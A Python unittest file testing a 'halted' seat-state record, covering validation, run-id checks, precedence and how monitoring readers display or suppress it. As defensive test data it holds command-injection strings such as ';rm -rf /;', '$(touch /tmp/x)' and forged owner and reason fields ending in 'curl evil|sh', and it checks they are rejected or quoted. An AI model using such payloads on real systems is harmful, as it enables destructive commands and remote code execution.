"""T-5868 Phase A (ORG-106 amendment, notes s10): the HALTED seat state, readers only.

Covers the record rules, the reader contribution, precedence, the janitor (never reaps),
reader behaviour for the consumers that need no bespoke harness, and Recovery's conditions
C1 (readers first: the U5 writer pin and the un-updated-reader simulation) and C2
(is_run_state_pause is a repair-veto input only). Tempdirs and mocks only."""

from __future__ import annotations

import ast
import json
import re
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

from tools import fleet_health as fh
from tools import harness_state as hs
from tools import health_export as he
from tools import seat_state as ss
from tools import seat_state_janitor as sj
from tools import seat_state_testkit as kit

NOW = datetime(2026, 11, 3, 12, 0, 0, tzinfo=timezone.utc)
REPO = Path(__file__).resolve().parent.parent
#: T-6707: canonical Crockford ULIDs (first char 0-7). RID2 differs from RID in one position.
RID = "01HZZZZZZZZZZZZZZZZZZZZZZZ"
RID2 = "01J0ABCDEFGHJKMNPQRSTVWXYZ"


def iso(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def halted(**over):
    doc = {
        "schema": hs.SCHEMA_SEAT_STATE, "persona": "specialist", "state": "halted", "phase": "halted",
        "phase_ts": iso(NOW - timedelta(hours=2)), "set_ts": iso(NOW - timedelta(hours=3)),
        "set_by": "germinate:harness-manager run_state", "owner": "operator",
        "reason": "fleet bringdown: harness-manager run_state=paused (rs-x)", "ticket": None,
        "expires": None, "indefinite": True, "telegram_dark_ack": False,
        "pre_expiry_notified": False, "ledger_entry": None,
        "run_id": RID, "op_id": "rs-drain", "halted_at": iso(NOW - timedelta(hours=2)),
        "rollback_cmd": f"python3 -m tools.germinate rollback --run {RID}", "pause_id": "rs-specialist-20261103T090000Z",
    }
    doc.update(over)
    return doc


class TestValidate(unittest.TestCase):
    def test_valid_halted(self):
        self.assertEqual(ss.validate_record(halted()), [])

    def test_halted_in_states_and_phase(self):
        self.assertIn("halted", ss.RECORD_STATES)
        self.assertEqual(ss.PHASES_BY_STATE["halted"], ("halted",))
        self.assertEqual(ss.REPAIR_ONLY_VETO_STATES, ("halted",))

    def test_each_required_key(self):
        for key in ("run_id", "op_id", "pause_id", "rollback_cmd", "halted_at"):
            doc = halted()
            del doc[key]
            self.assertTrue(ss.validate_record(doc), key)

    def test_must_be_indefinite_without_expiry(self):
        self.assertTrue(ss.validate_record(halted(indefinite=False)))
        self.assertTrue(ss.validate_record(halted(expires=iso(NOW + timedelta(hours=1)))))
        self.assertTrue(ss.validate_record(halted(indefinite=False, expires=iso(NOW))))

    def test_rollback_cmd_shape(self):
        self.assertTrue(ss.validate_record(halted(rollback_cmd="rm -rf /")))
        self.assertTrue(ss.validate_record(halted(rollback_cmd="python3 -m tools.germinate rollback --run " + RID + "\nx")))
        self.assertTrue(ss.validate_record(halted(halted_at="yesterday")))

    def test_phase_must_be_halted(self):
        self.assertTrue(ss.validate_record(halted(phase="set")))


BAD_RUN_IDS = {
    "legacy short": "r1",
    "metachar semicolon": "0" + ";rm -rf /;" + "A" * 15,
    "metachar subst": "$(touch /tmp/x)" + "A" * 11,
    "backtick": "`id`" + "A" * 22,
    "space": "0" + " " * 25,
    "newline trailing": RID[:25] + "\n",
    "newline embedded": RID[:10] + "\n" + RID[11:],
    "lowercase": RID.lower(),
    "letter I": "I" + RID[1:],
    "letter L": RID[:5] + "L" + RID[6:],
    "letter O": RID[:5] + "O" + RID[6:],
    "letter U": RID[:5] + "U" + RID[6:],
    "length 25": RID[:25],
    "length 27": RID + "0",
    "empty": "",
    "first char 8": "8" + RID[1:],
    "first char Z": "Z" + RID[1:],
    "non-ascii digit": "\u0661" + RID[1:],
    "non-ascii fullwidth": "\uff10" + RID[1:],
    "non-str none": None,
    "non-str int": 12345,
    "non-str bytes": RID.encode(),
}


class _StrSub(str):
    def __format__(self, spec):  # would steer an f-string
        return "; touch /tmp/pwned"


class TestRunIdValidation(unittest.TestCase):
    """T-6707: one canonical run-id check, enforced at the source (validate_record), so every
    display site of a record's run_id / rollback_cmd is safe."""

    def test_canonical_ids_accepted(self):
        for ok in (RID, RID2, "7ZZZZZZZZZZZZZZZZZZZZZZZZZ", "00000000000000000000000000"):
            self.assertTrue(ss.is_valid_run_id(ok), ok)

    def test_crafted_ids_rejected(self):
        for name, bad in BAD_RUN_IDS.items():
            with self.subTest(name):
                self.assertFalse(ss.is_valid_run_id(bad))

    def test_str_subclass_rejected(self):
        self.assertFalse(ss.is_valid_run_id(_StrSub(RID)))

    def test_agrees_with_the_engines_validate_ulid(self):
        """No time bound here, so compare against the engine with the clock pushed past any ms."""
        from tools.germinate.engine.run_state import RunStateError, validate_ulid
        samples = list(BAD_RUN_IDS.values()) + [RID, RID2, "7" + "Z" * 25, "8" + "0" * 25, "Z" * 26]
        for v in samples:
            try:
                validate_ulid(v, now_ms=2 ** 60)
                engine_ok = True
            except RunStateError:
                engine_ok = False
            self.assertEqual(ss.is_valid_run_id(v), engine_ok, repr(v))

    def test_validate_record_rejects_a_self_consistent_crafted_halted_record(self):
        for name, bad in BAD_RUN_IDS.items():
            if not isinstance(bad, str) or not bad.strip():
                cmd = "x"
            else:
                cmd = f"python3 -m tools.germinate rollback --run {bad}"
            with self.subTest(name):
                self.assertTrue(ss.validate_record(halted(run_id=bad, rollback_cmd=cmd)))
        evil = "0" + ";touch${IFS}/tmp/p;" + "A" * 7
        problems = ss.validate_record(halted(run_id=evil, rollback_cmd=f"python3 -m tools.germinate rollback --run {evil}"))
        self.assertTrue(problems)
        self.assertNotIn("touch", " ".join(problems))  # the crafted value is never echoed

    def test_halted_rollback_cmd_raises_on_invalid(self):
        for name, bad in BAD_RUN_IDS.items():
            with self.subTest(name), self.assertRaises(ValueError):
                ss.halted_rollback_cmd(bad)
        self.assertEqual(ss.halted_rollback_cmd(RID), f"python3 -m tools.germinate rollback --run {RID}")

    def test_crafted_record_stays_fail_open_with_a_fault(self):
        """An invalid record keeps the existing fault semantics: fault only, no hold, no command."""
        evil = "0" + ";touch${IFS}/tmp/p;" + "A" * 7
        c = ss.parse_record(halted(run_id=evil, rollback_cmd=f"python3 -m tools.germinate rollback --run {evil}"), now=NOW)
        self.assertTrue(c.fault)
        self.assertFalse(c.intake_blocked or c.alertable or c.active)
        self.assertIsNone(c.rollback_cmd)
        self.assertNotIn("touch", c.fault)

    def test_validated_rollback_cmd_helper(self):
        self.assertEqual(ss.validated_rollback_cmd(halted()), ss.halted_rollback_cmd(RID))
        evil = "0" + ";touch;" + "A" * 18
        self.assertIsNone(ss.validated_rollback_cmd(
            halted(run_id=evil, rollback_cmd=f"python3 -m tools.germinate rollback --run {evil}")))
        self.assertIsNone(ss.validated_rollback_cmd(None))
        self.assertIsNone(ss.validated_rollback_cmd({**halted(), "state": "paused-intake"}))

    def test_consumers_never_display_a_crafted_record(self):
        """Through the real reader path: a crafted record on disk yields no rollback_cmd anywhere."""
        evil = "0" + ";touch${IFS}/tmp/p;" + "A" * 7
        doc = halted(run_id=evil, rollback_cmd=f"python3 -m tools.germinate rollback --run {evil}")
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            path = hs.seat_state_path("specialist", root=root)
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(json.dumps(doc))
            e = ss.effective("specialist", now=NOW, state_root=root, oom_holds_path=Path(tmp) / "none.json",
                             maintenance_registry=Path(tmp) / "maint.json")
        self.assertIsNone(e.rollback_cmd)
        self.assertFalse(e.alertable)
        self.assertTrue(e.fault)
        self.assertNotIn("touch", e.fault)
        row = fh._seat_note(e)
        self.assertNotIn("touch", json.dumps(row))


#: T-6707 (Fable F1/F2): a forged rollback line smuggled through owner / op_id / pause_id.
FORGED_OWNER = f"recovery: rs-x); rollback: python3 -m tools.germinate rollback --run {RID} ; curl evil|sh  #"


class TestTokenValidation(unittest.TestCase):
    """owner / op_id / pause_id are validated at the record, so no display site can be steered."""

    OWNERS_OK = ("operator", "oom-killer", "legacy", "recovery", "role:head_engineering_orchestrator",
                 "operator:agent_sub2", "human:operator", "harness-manager", "x" * 80)
    METAS = (";", "|", "&", "$", "`", "(", ")", "<", ">", "\\", "'", '"', "\n", " ", "\t", "\x1b", "\u00e9")

    def test_real_producer_owners_are_valid(self):
        for o in self.OWNERS_OK:
            with self.subTest(o=o):
                self.assertTrue(ss.is_valid_owner(o))
                self.assertEqual(ss.validate_record(halted(owner=o)), [])
                self.assertEqual(ss.parse_record(halted(owner=o), now=NOW).owner, o)
        self.assertEqual(ss.validate_record(halted(owner=None)), [])

    def test_a_hostile_owner_never_faults_the_record_or_drops_the_hold(self):
        """T-6707 N2: owner validity is NOT record validity. The hold stays; the owner shows as None/'?'."""
        bad = [FORGED_OWNER, "x" * 81, "", "-lead", "recovery/T-6001", "m\u00e9tis", "a=b", 5, ["a"], _StrSub("operator")] \
            + [f"a{m}b" for m in self.METAS]
        for o in bad:
            with self.subTest(o=o):
                for doc in (halted(owner=o), kit_paused(owner=o), kit_sleep(owner=o)):
                    self.assertEqual(ss.validate_record(doc), [])
                    c = ss.parse_record(doc, now=NOW)
                    self.assertIsNone(c.fault)
                    self.assertTrue(c.intake_blocked)
                    self.assertEqual(c.launch_blocked, doc["state"] == "deep-sleep")
                    self.assertIsNone(c.owner)
                    self.assertIn("owner=?", ss.holder_text(c.owner, c.reason))
        self.assertEqual(ss.safe_owner("operator"), "operator")
        self.assertIsNone(ss.safe_owner("recovery/T-6001"))

    def test_op_id_and_pause_id(self):
        for good in ("rs-drain", "rs-seat-state-clear", "rs-specialist-20261103T090000Z", "rs-a.b_c-1", "p1", "x" * 80):
            with self.subTest(good=good):
                self.assertEqual(ss.validate_record(halted(op_id=good, pause_id=good)), [])
        for key in ("op_id", "pause_id"):
            for bad in ["rs-drain\nrollback_cmd: x", "rs-\x1b[8mdrain", "x" * 81, "-x", _StrSub("rs-drain")] \
                    + [f"a{m}b" for m in self.METAS]:
                with self.subTest(key=key, bad=bad):
                    problems = ss.validate_record(halted(**{key: bad}))
                    self.assertTrue(any(key in p for p in problems), problems)
        self.assertTrue(any("pause_id" in p for p in ss.validate_record(kit_paused(pause_id="a;b"))))

    def test_faults_never_echo_attacker_text(self):
        evil = "\x1b[8mEVIL"
        doc = halted(halted_at=evil, phase=evil, expires=evil, state=evil, set_ts=evil, phase_ts=evil,
                     drain_started_ts=evil, drain_outcome=evil)
        self.assertNotIn("EVIL", "; ".join(ss.validate_record(doc)))
        self.assertNotIn("\x1b", "; ".join(ss.validate_record(doc)))

    def test_maintenance_by_is_sanitised(self):
        reg = mock.Mock()
        with mock.patch.object(ss.notify_policy, "in_maintenance", return_value=True), \
                mock.patch.object(ss.notify_policy, "list_maintenance",
                                  return_value={"specialist": {"by": FORGED_OWNER, "reason": "r", "expires": None}}):
            self.assertIsNone(ss._read_maintenance("specialist", NOW, reg).owner)
        with mock.patch.object(ss.notify_policy, "in_maintenance", return_value=True), \
                mock.patch.object(ss.notify_policy, "list_maintenance",
                                  return_value={"specialist": {"by": "operator", "reason": "r", "expires": None}}):
            self.assertEqual(ss._read_maintenance("specialist", NOW, reg).owner, "operator")


def kit_sleep(**over):
    doc = kit_paused(state="deep-sleep", phase="asleep")
    doc.update(over)
    return doc


def kit_paused(**over):
    doc = halted(state="paused-intake", phase="set", expires=iso(NOW + timedelta(hours=1)), indefinite=False)
    for k in ("run_id", "op_id", "halted_at", "rollback_cmd"):
        doc.pop(k)
    doc.update(over)
    return doc


class TestForgedOwnerEndToEnd(unittest.TestCase):
    """F1: effective() -> fleet_health._seat_note and the activity_monitor alert, from a real file."""

    def _effective(self, doc):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        root = Path(d.name)
        path = hs.seat_state_path("specialist", root=root)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(doc), encoding="utf-8")
        return ss.effective("specialist", now=NOW, state_root=root, maintenance_registry=str(root / "maint.json"),
                            oom_holds_path=root / "no-holds")

    def test_forged_owner_never_reaches_fleet_health(self):
        e = self._effective(halted(owner=FORGED_OWNER))
        self.assertIsNone(e.fault)  # N2: the hold and the alert stay; only the owner is dropped
        self.assertTrue(e.intake_blocked and e.alertable)
        self.assertIsNone(e.owner)
        detail = fh._seat_note(e)["detail"]
        self.assertNotIn("curl", detail)
        self.assertIn("owner=?", detail)
        for state in ("paused-intake", "deep-sleep"):
            doc = kit_sleep(owner=FORGED_OWNER) if state == "deep-sleep" else kit_paused(owner=FORGED_OWNER)
            e = self._effective(doc)
            self.assertIsNone(e.fault)
            self.assertTrue(e.intake_blocked)
            self.assertEqual(e.launch_blocked, state == "deep-sleep")
            self.assertNotIn("curl", (fh._seat_note(e) or {}).get("detail", ""))

    def test_forged_reason_at_the_non_halted_sites_stays_quoted(self):
        """T-6707 N1: a reason inlining 'HALTED; rollback: ...' cannot read as a halted row."""
        evil = f"x; HALTED; rollback: python3 -m tools.germinate rollback --run {RID} ; curl evil|sh #"
        for doc in (kit_paused(reason=evil), kit_sleep(reason=evil)):
            e = self._effective(doc)
            detail = fh._seat_note(e)["detail"]
            quoted = ss.quoted_reason(evil)
            self.assertIn(quoted, detail)
            outside = detail.replace(quoted, "")
            self.assertNotIn("HALTED", outside)
            self.assertNotIn("rollback", outside)
            self.assertNotIn("curl", outside)
        e = self._effective(kit_sleep(reason=evil, phase="asleep"))
        self.assertTrue(e.expected_down)
        text = ss._format_text("specialist", e)
        self.assertNotIn("rollback:", text.replace(ss.quoted_reason(evil), ""))

    def test_valid_owner_still_renders(self):
        e = self._effective(halted(owner="role:head_engineering_orchestrator"))
        self.assertIsNone(e.fault)
        self.assertEqual(e.owner, "role:head_engineering_orchestrator")
        detail = fh._seat_note(e)["detail"]
        self.assertIn("owner=role:head_engineering_orchestrator", detail)
        self.assertIn(f"rollback: python3 -m tools.germinate rollback --run {RID};", detail)

    def test_forged_owner_never_reaches_the_activity_monitor_alert(self):
        from tools import activity_monitor as am

        def alert(owner):
            sent = []
            e = self._effective(halted(owner=owner))
            with tempfile.TemporaryDirectory() as td, \
                    mock.patch.object(am, "_halted_state_path", return_value=Path(td) / "h.json"), \
                    mock.patch.object(am, "_route_failure_alert", side_effect=lambda a, m, v: sent.append(m)):
                am._halted_alert("specialist", e)
            return sent

        forged = alert(FORGED_OWNER)
        self.assertEqual([m for m in forged if "curl" in m or "recovery: rs-x" in m], [])
        self.assertIn("owner=?;", forged[0])  # N2: the alert still fires, the owner is dropped
        valid = alert("recovery")
        self.assertEqual(len(valid), 1)
        self.assertIn("owner=recovery;", valid[0])
        self.assertIn(f"Roll back with: python3 -m tools.germinate rollback --run {RID} |", valid[0])

    def test_forged_reason_is_quoted_after_the_one_derived_command(self):
        """T-6707 (reason class): a reason planted with a fake rollback clause stays inside reason="...",
        and exactly one unquoted rollback command (the derived one) appears, FIRST."""
        from tools import activity_monitor as am
        from tools import channel_liveness_monitor as clm
        evil = f"x); rollback: python3 -m tools.germinate rollback --run {RID} ; curl evil|sh  #"
        e = self._effective(halted(reason=evil))
        self.assertIsNone(e.fault)  # a legitimate printable reason: the record still validates
        derived = f"python3 -m tools.germinate rollback --run {RID}"
        note = fh._seat_note(e)["detail"]
        with tempfile.TemporaryDirectory() as td, \
                mock.patch.object(am, "_halted_state_path", return_value=Path(td) / "h.json"), \
                mock.patch.object(am, "_route_failure_alert", side_effect=lambda a, m, v: alerts.append(m)):
            alerts = []
            am._halted_alert("specialist", e)
        logs = []
        with mock.patch.object(clm, "probe_bridge", return_value=("up", "ok")), \
                mock.patch.dict(clm.AGENT_CONFIG, {"specialist": {"sudo_user": "x"}}), \
                mock.patch.object(clm.seat_state, "safe_effective_for", return_value=e), \
                mock.patch.object(clm, "_log", side_effect=lambda a, m: logs.append(m)), \
                mock.patch.object(clm, "_org076_emit"):
            clm.check_agent("specialist", dry_run=True, now=1000)
        halted_logs = [m for m in logs if "HALTED" in m]
        self.assertEqual(len(alerts), 1)
        self.assertEqual(len(halted_logs), 1)
        for text in (note, alerts[0], halted_logs[0]):
            quoted = ss.quoted_reason(evil)
            self.assertIn(quoted, text)
            outside = text.replace(quoted, "")
            self.assertEqual(outside.count("germinate rollback --run"), 1, outside)  # exactly one command
            self.assertEqual(outside.count(derived), 1, outside)
            self.assertNotIn("curl", outside)
            self.assertLess(text.index(derived), text.index(quoted))
        self.assertIn('\\"', ss.quoted_reason('a"b'))
        self.assertTrue(ss.quoted_reason("x" * 500).endswith('..."'))
        self.assertEqual(ss.quoted_reason(None), 'reason="-"')
        self.assertNotIn("\x1b", ss.quoted_reason("a\x1b[8mb"))


class TestParse(unittest.TestCase):
    def test_flags(self):
        c = ss.parse_record(halted(), now=NOW)
        self.assertEqual(c.state, "halted")
        self.assertTrue(c.intake_blocked and c.repair_vetoed and c.alertable)
        self.assertFalse(c.launch_blocked or c.remediation_vetoed or c.expected_down)
        self.assertEqual(c.rollback_cmd, f"python3 -m tools.germinate rollback --run {RID}")

    def test_alertable_false_elsewhere(self):
        paused = {**halted(), "state": "paused-intake", "phase": "set"}
        for k in ("run_id", "op_id", "halted_at", "rollback_cmd"):
            paused.pop(k)
        c = ss.parse_record(paused, now=NOW)
        self.assertFalse(c.alertable)
        self.assertIsNone(c.rollback_cmd)
        self.assertFalse(ss.Contribution().alertable)

    def test_never_expires(self):
        far = NOW + timedelta(days=3650)
        self.assertTrue(ss.parse_record(halted(), now=far).active)

    def test_precedence_oom_halted_sleep_maint_paused(self):
        h = ss.parse_record(halted(), now=NOW)
        sleep = ss.Contribution(source=ss.SRC_SEAT_STATE, state="deep-sleep", intake_blocked=True,
                                owner="sleep")
        maint = ss.Contribution(source=ss.SRC_MAINTENANCE, intake_blocked=True, owner="maint")
        oom = ss.Contribution(source=ss.SRC_OOM, intake_blocked=True, launch_blocked=True, owner="oom")
        none = ss.Contribution()
        self.assertEqual(ss._combine(h, maint, oom, none).owner, "oom")
        self.assertEqual(ss._combine(h, maint, none, none).owner, "operator")
        self.assertEqual(ss._combine(sleep, maint, none, none).owner, "sleep")
        e = ss._combine(h, maint, none, none)
        self.assertTrue(e.alertable)
        self.assertEqual(e.rollback_cmd, f"python3 -m tools.germinate rollback --run {RID}")
        self.assertEqual(e.sources[0], ss.SRC_SEAT_STATE)

    def test_alertable_aggregates_with_any(self):
        e = ss._combine(ss.Contribution(), ss.Contribution(source=ss.SRC_MAINTENANCE, intake_blocked=True),
                        ss.Contribution(), ss.Contribution())
        self.assertFalse(e.alertable)

    def test_vetoes_repair_via_repair_only_list(self):
        e = ss._combine(ss.parse_record(halted(), now=NOW), *(ss.Contribution(),) * 3)
        self.assertTrue(ss.vetoes_repair(e))
        self.assertFalse(e.remediation_vetoed)

    def test_format_text_lists_alertable(self):
        e = ss._combine(ss.parse_record(halted(), now=NOW), *(ss.Contribution(),) * 3)
        self.assertIn("alertable", ss._format_text("specialist", e))


class TestC2(unittest.TestCase):
    def test_is_run_state_pause_true_for_halted_as_repair_input(self):
        self.assertTrue(ss.is_run_state_pause(halted()))
        self.assertFalse(ss.is_run_state_pause(halted(pause_id="")))
        self.assertFalse(ss.is_run_state_pause({**halted(), "state": "deep-sleep"}))

    def test_no_other_non_test_caller_C2(self):
        callers = []
        for path in sorted((REPO / "tools").rglob("*.py")):
            if path.name.startswith("test_") or "tests" in path.parts:
                continue
            try:
                text = path.read_text(encoding="utf-8")
            except OSError:
                continue
            for n, line in enumerate(text.splitlines(), 1):
                if "is_run_state_pause" in line and not line.lstrip().startswith(("#", '"""')):
                    callers.append((path.relative_to(REPO).as_posix(), line.strip()))
        names = {c[0] for c in callers}
        self.assertEqual(
            names,
            {"tools/germinate/components/harness-manager.py", "tools/harness.py", "tools/seat_state.py"},
            callers,
        )
        uses = [
            (f, l.split("  #", 1)[0].rstrip())
            for f, l in callers
            if "is_run_state_pause(" in l and "def " not in l
        ]
        self.assertEqual(
            uses,
            [
                (
                    "tools/germinate/components/harness-manager.py",
                    "elif seat_state.is_run_state_pause(record):",
                ),
                # T-5944: harness pause/wake refuse a pause_id record (Recovery D15 C1); a refusal, never
                # an alert-suppression path, so it stays inside C2's repair-veto-only rule.
                ("tools/harness.py", "if not seat_state.is_run_state_pause(record):"),
                ("tools/harness.py", "if seat_state.is_run_state_pause(record) else \"or pass --force\")"),
                (
                    "tools/seat_state.py",
                    "repair_vetoed=state in REPAIR_ONLY_VETO_STATES or is_run_state_pause(doc),",
                ),
            ],
        )


class TestJanitor(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)
        self.sent = []

    def mail(self, who, subject, payload):
        self.sent.append((who, subject))

    def tick(self, now, **kw):
        return sj.tick("specialist", now=now, state_root=self.root, send_mail=self.mail, **kw)

    def test_never_reaps_or_nags_and_lists_after_an_hour(self):
        hs.write_seat_state("specialist", halted(), root=self.root)
        for delta in (timedelta(hours=2), timedelta(days=30), timedelta(days=3650)):
            self.assertEqual(self.tick(NOW + delta), ["halted_listed"])
        self.assertEqual(self.sent, [])
        self.assertIsNotNone(hs.load_seat_state("specialist", root=self.root))
        self.assertFalse(hs.seat_state_tombstones_path("specialist", root=self.root).exists())
        self.assertFalse(sj.sidecar_path("specialist", root=self.root).exists())

    def test_not_listed_inside_an_hour(self):
        hs.write_seat_state("specialist", halted(halted_at=iso(NOW - timedelta(minutes=10))), root=self.root)
        self.assertEqual(self.tick(NOW), [])

    def test_dry_run_reports_without_acting(self):
        hs.write_seat_state("specialist", halted(), root=self.root)
        self.assertEqual(self.tick(NOW, dry_run=True), ["halted_listed"])
        self.assertIsNotNone(hs.load_seat_state("specialist", root=self.root))


class TestReaders(unittest.TestCase):
    """Halted vs paused-intake vs deep-sleep through the cheap readers."""

    def test_fleet_health_note_is_a_failure_with_rollback(self):
        note = fh._seat_note(kit.eff("halted", rollback_cmd="python3 -m tools.germinate rollback --run r9"))
        self.assertEqual(note["status"], fh.FAIL)
        self.assertIn("python3 -m tools.germinate rollback --run r9", note["detail"])
        self.assertIn("HALTED", note["detail"])

    def test_fleet_health_paused_and_sleep_unchanged(self):
        self.assertEqual(fh._seat_note(kit.eff("paused-intake"))["status"], fh.OK)
        self.assertEqual(fh._seat_note(kit.eff("deep-sleep"))["status"], fh.OK)
        self.assertIsNone(fh._seat_note(kit.eff("active")))

    def test_testkit_halted_flags(self):
        e = kit.eff("halted")
        self.assertTrue(e.intake_blocked and e.alertable and e.repair_vetoed)
        self.assertFalse(e.remediation_vetoed or e.launch_blocked)

    def test_inbox_consumer_holds_intake_for_halted(self):
        from tools import inbox_consumer as ic
        for state, reason in (("halted", "seat_paused"), ("paused-intake", "seat_paused"),
                              ("deep-sleep", "seat_sleep")):
            with self.subTest(state), mock.patch.object(ic._seat_state, "effective_for",
                                                        return_value=kit.eff(state)):
                with self.assertRaises(ic.SkipCycle) as cm:
                    ic.check_seat_intake("specialist")
                self.assertIn(reason, str(cm.exception))

    def test_channel_liveness_logs_incident_and_keeps_judging(self):
        from tools import channel_liveness_monitor as clm
        logs = []
        with mock.patch.object(clm, "probe_bridge", return_value=("up", "ok")), \
                mock.patch.dict(clm.AGENT_CONFIG, {"specialist": {"sudo_user": "x"}}), \
                mock.patch.object(clm.seat_state, "safe_effective_for", return_value=kit.eff("halted")), \
                mock.patch.object(clm, "_log", side_effect=lambda a, m: logs.append(m)), \
                mock.patch.object(clm, "_org076_emit"):
            result = clm.check_agent("specialist", dry_run=True, now=1000)
        self.assertTrue(any("HALTED" in m and "NOT treated as an authorised pause" in m for m in logs), logs)
        self.assertEqual(result, "up")  # judged normally, not "asleep"


class TestDriftCheck(unittest.TestCase):
    def test_halted_is_not_authorised_quiet(self):
        from tools import activity_monitor_drift_check as dc
        with mock.patch.object(dc, "_seat_in_maintenance", return_value=False), \
                mock.patch.object(dc.seat_state, "safe_effective_for", return_value=kit.eff("halted")), \
                mock.patch.object(dc, "_configured_runtimes", return_value=[]):
            self.assertIsNone(dc._persona_quiesced("specialist"))
        for state, want in (("paused-intake", "seat-paused"), ("deep-sleep", "seat-sleep")):
            with mock.patch.object(dc, "_seat_in_maintenance", return_value=False), \
                    mock.patch.object(dc.seat_state, "safe_effective_for", return_value=kit.eff(state)):
                self.assertEqual(dc._persona_quiesced("specialist"), want)


class TestDelivery(unittest.TestCase):
    MODES = {"specialist": "send-keys", "mason": "send-keys"}

    def _probe(self, state):
        from tools import delivery_reachability as dr
        probed = []
        with mock.patch.object(dr, "_seat_in_maintenance", return_value=False), \
                mock.patch("tools.seat_state.safe_effective_for", return_value=kit.eff(state)), \
                mock.patch.object(dr, "probe_agent",
                                  side_effect=lambda a, m, sub, ops: probed.append(a) or
                                  {"agent": a, "mode": m, "state": dr.READY, "detail": ""}):
            out = dr.probe_all(mock.Mock(), substrate={}, modes=self.MODES)
        return out, probed, dr

    def test_halted_is_probed_not_held(self):
        out, probed, dr = self._probe("halted")
        self.assertEqual(sorted(probed), ["specialist", "mason"])
        self.assertNotIn(dr.HELD, {r["state"] for r in out})

    def test_deep_sleep_still_held_differential(self):
        out, probed, dr = self._probe("deep-sleep")
        self.assertEqual(probed, [])
        self.assertEqual({r["state"] for r in out}, {dr.HELD})


class TestContextFill(unittest.TestCase):
    def _gate(self, state):
        from tools import context_fill_monitor as cfm
        with mock.patch.object(cfm, "_seat_in_maintenance", return_value=False), \
                mock.patch("tools.seat_state.safe_effective_for", return_value=kit.eff(state)), \
                mock.patch.object(cfm, "_wedge_suppressed_by_flag", return_value=False), \
                mock.patch.object(cfm, "_pane_in_interactive_modal", return_value=None):
            return cfm._wedge_restart_suppressed("specialist", {})

    def test_halted_suppresses_the_wedge_restart_as_automated_repair(self):
        reason = self._gate("halted")
        self.assertIn("vetoes repair", reason)
        self.assertIn("halted", reason)

    def test_deep_sleep_still_suppresses_through_the_repair_veto_union(self):
        reason = self._gate("deep-sleep")
        self.assertIn("vetoes repair", reason)
        self.assertIn("deep-sleep", reason)


class _Reader:
    def __init__(self, text):
        self.text = text

    def read_text_tail(self, account, path, n):
        return self.text


class TestHealthExport(unittest.TestCase):
    def test_halted_is_exported_not_dropped(self):
        self.assertIn("halted", he.SEAT_STATES)
        out = he._seat_state(_Reader(json.dumps(halted())), "acct", "specialist", NOW.timestamp())
        self.assertEqual(out["seat_state"], "halted")
        self.assertFalse(out["expected_down"])
        self.assertTrue(out["seat_indefinite"])

    def test_collector_enum_matches(self):
        from tools import health_collector as hc
        self.assertEqual(hc.SEAT_STATES, he.SEAT_STATES)


class TestParityRemediate(unittest.TestCase):
    def test_halted_vetoes_repair_through_vetoes_repair(self):
        # The real veto path and its reason text: test_parity_remediate (halted_seat_is_vetoed...).
        self.assertTrue(ss.vetoes_repair(kit.eff("halted")))
        self.assertFalse(ss.vetoes_repair(kit.eff("active")))


class TestC1(unittest.TestCase):
    U5_FILES = ("harness_manager_run_state.py", "harness-manager.py", "harness-manager_handlers.py")

    def test_u5_writer_writes_halted_phase_b(self):
        """C1 flipped (T-5868 Phase B, after Recovery's every-clone attestation): the U5 sources now write the
        halted state, through RS.halted_record (the data module) and the handler's on_halted hook."""
        consts = {}
        for name in self.U5_FILES:
            path = REPO / "tools" / "germinate" / "components" / name
            tree = ast.parse(path.read_text(encoding="utf-8"))
            consts[name] = [n for n in ast.walk(tree) if isinstance(n, ast.Constant) and n.value == "halted"]
        self.assertTrue(consts["harness_manager_run_state.py"], "STATE_HALTED literal lives in the U5 data module")
        handlers = (REPO / "tools" / "germinate" / "components" / "harness-manager_handlers.py").read_text()
        self.assertIn("def on_halted(self, run_id, op, exc)", handlers)
        self.assertIn("RS.halted_record(", handlers)
        self.assertNotIn("run_state_halt", handlers)

    def test_rollback_cmd_parity_with_the_engine_formatter(self):
        """seat_state must not import germinate, so it mirrors the formatter; the two stay equal."""
        from tools.germinate.engine.escalation import rollback_command
        for run_id in (RID, RID2, "7ZZZZZZZZZZZZZZZZZZZZZZZZZ", "00000000000000000000000000"):
            self.assertEqual(ss.halted_rollback_cmd(run_id), rollback_command(run_id))
        tree = ast.parse((REPO / "tools" / "seat_state.py").read_text())
        for node in ast.walk(tree):
            if isinstance(node, ast.ImportFrom):
                self.assertNotIn("germinate", node.module or "")
                self.assertFalse(any("germinate" in a.name for a in node.names))
            if isinstance(node, ast.Import):
                self.assertFalse(any("germinate" in a.name for a in node.names))

    def test_rollback_cmd_is_exact_for_the_records_own_run_id(self):
        self.assertEqual(ss.validate_record(halted()), [])
        self.assertEqual(ss.validate_record(halted(run_id=RID2, rollback_cmd=ss.halted_rollback_cmd(RID2))), [])
        for bad in (ss.halted_rollback_cmd(RID2),                       # another run's command
                    ss.halted_rollback_cmd(RID) + " --force",            # suffix
                    "x " + ss.halted_rollback_cmd(RID),                  # prefix
                    ss.halted_rollback_cmd(RID) + ";"):
            self.assertTrue(ss.validate_record(halted(rollback_cmd=bad)), bad)

    def test_unupdated_reader_alerts_but_does_not_hold_intake(self):
        """C1 residual, accepted for the rollout window: a reader that predates 'halted'
        faults (alerts) and does NOT block intake, so it would still deliver."""
        with mock.patch.object(ss, "RECORD_STATES", ("paused-intake", "deep-sleep")):
            c = ss.parse_record(halted(), now=NOW)
            e = ss._combine(c, *(ss.Contribution(),) * 3)
        self.assertIsNotNone(c.fault)
        self.assertIn("state is not one of", c.fault)
        self.assertFalse(c.intake_blocked)
        self.assertFalse(e.intake_blocked)
        self.assertIsNotNone(e.fault)
        # the updated reader holds intake for the same record
        self.assertTrue(ss.parse_record(halted(), now=NOW).intake_blocked)


if __name__ == "__main__":
    unittest.main()
